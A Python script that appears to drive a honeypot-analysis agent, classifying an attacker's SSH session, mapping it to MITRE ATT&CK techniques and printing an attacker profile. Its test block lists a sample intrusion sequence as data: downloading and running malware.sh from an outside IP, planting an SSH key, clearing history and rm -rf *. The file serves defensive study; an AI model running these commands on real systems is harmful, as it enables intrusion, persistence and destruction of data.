import os
import json
import sys
sys.path.append(os.path.expanduser("~/ai-honeypot"))

from dotenv import load_dotenv
load_dotenv()

from agent.tools.ip_lookup import lookup_ip
from agent.tools.command_classifier import classify_session
from agent.tools.skill_assessor import assess_skill
from agent.tools.mitre_mapper import map_to_mitre
from agent.tools.profile_generator import generate_profile, print_profile_card

def run_agent(session: dict) -> dict:
    session_id = session.get("session_id", "unknown")
    ip = session.get("src_ip", "0.0.0.0")
    commands = session.get("commands", [])
    login_attempts = session.get("login_attempts", 0)
    duration = session.get("duration", 0)

    print(f"\n[Agent] Processing session {session_id} from {ip}")

    # Tool 1 — IP Lookup
    print("[Tool 1] IP Lookup...")
    ip_data = lookup_ip(ip)

    # Tool 2 — Command Classifier
    print("[Tool 2] Classifying commands...")
    classification = classify_session(commands)
    label_counts = classification["label_counts"]

    # Tool 3 — Skill Assessor
    print("[Tool 3] Assessing skill level...")
    skill_data = assess_skill(
        label_counts=label_counts,
        total_commands=len(commands),
        login_attempts=login_attempts,
        session_duration=duration
    )

    # Tool 4 — MITRE ATT&CK Mapper
    print("[Tool 4] Mapping MITRE techniques...")
    mitre_techniques = map_to_mitre(label_counts, commands)

    # Tool 5 — Profile Generator
    print("[Tool 5] Generating attacker profile...")
    profile = generate_profile(
        ip_data=ip_data,
        skill_data=skill_data,
        label_counts=label_counts,
        mitre_techniques=mitre_techniques,
        commands=commands,
        session_id=session_id
    )

    return profile


if __name__ == "__main__":
    # Test with a fake session
    test_session = {
        "session_id": "test-001",
        "src_ip": "185.220.101.47",
        "commands": [
            "uname -a",
            "whoami",
            "cat /etc/passwd",
            "free -m",
            "ssh root@192.168.1.5",
            "wget http://209.141.42.231/malware.sh",
            "chmod 777 malware.sh",
            "sh malware.sh",
            "crontab -e",
            "mkdir .ssh",
            "echo 'ssh-rsa AAAA...' >> .ssh/authorized_keys",
            "history -c",
            "rm -rf *"
        ],
        "login_attempts": 5,
        "duration": 120.5
    }

    profile = run_agent(test_session)
    print_profile_card(profile)
